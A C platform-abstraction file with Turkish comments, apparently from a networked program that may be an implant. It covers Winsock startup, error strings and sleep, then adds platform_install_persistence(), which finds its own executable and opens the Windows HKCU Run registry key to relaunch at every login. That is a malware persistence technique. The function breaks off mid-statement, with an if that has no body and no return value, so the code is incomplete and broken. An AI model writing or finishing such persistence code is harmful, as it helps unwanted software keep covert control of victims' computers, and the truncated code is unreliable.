/*
 * Platform Implementasyonu
 * platform.c
 */

#include "../../include/platform.h"
#include "../../include/config.h"

int platform_init(void)
{
#ifdef _WIN32
    WSADATA wsa_data;
    int result = WSAStartup(MAKEWORD(2, 2), &wsa_data);
    if (result != 0) {
        LOG_ERROR("WSAStartup başarısız: %d", result);
        return -1;
    }
    LOG_DEBUG("Winsock başlatıldı");
#else
    #include <signal.h>
    signal(SIGPIPE, SIG_IGN);
    LOG_DEBUG("Platform başlatıldı (POSIX)");
#endif
    return 0;
}

void platform_cleanup(void)
{
#ifdef _WIN32
    WSACleanup();
    LOG_DEBUG("Winsock temizlendi");
#else
    LOG_DEBUG("Platform temizlendi");
#endif
}

int platform_get_error(void)
{
#ifdef _WIN32
    return WSAGetLastError();
#else
    return errno;
#endif
}

const char* platform_error_string(char *buffer, size_t buf_size, int error_code)
{
    if (!buffer || buf_size == 0) return "invalid buffer";

#ifdef _WIN32
    FormatMessageA(
        FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL, error_code, MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
        buffer, (DWORD)buf_size, NULL
    );
    size_t len = strlen(buffer);
    while (len > 0 && (buffer[len-1] == '\n' || buffer[len-1] == '\r'))
        buffer[--len] = '\0';
#else
    snprintf(buffer, buf_size, "%s", strerror(error_code));
#endif
    return buffer;
}

void platform_sleep_ms(unsigned int milliseconds)
{
#ifdef _WIN32
    Sleep(milliseconds);
#else
    usleep(milliseconds * 1000);
#endif
}
   
int platform_install_persistence(){
  #ifdef _WIN32

  /* Windows Kalıcılık: Registry (Kayıt Defteri) yöntemi */
  char path[MAX_PATH];
  HKEY hkey;
  
  // 1. Kendi çalışan dosyamızın yolunu bul
  if(GetModuleFileName(NULL,path,MAX_PATH) == 0){
    return -1;
  }
  // 2. Windows'un başlangıç (Run) anahtarını aç
  const char *run_key = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
  if(RegOpenKeyExA(HKEY_CURRENT_USER, run_key, 0,KEY_SET_VALUE, &hkey) != ERROR_SUCCESS)




  #endif

}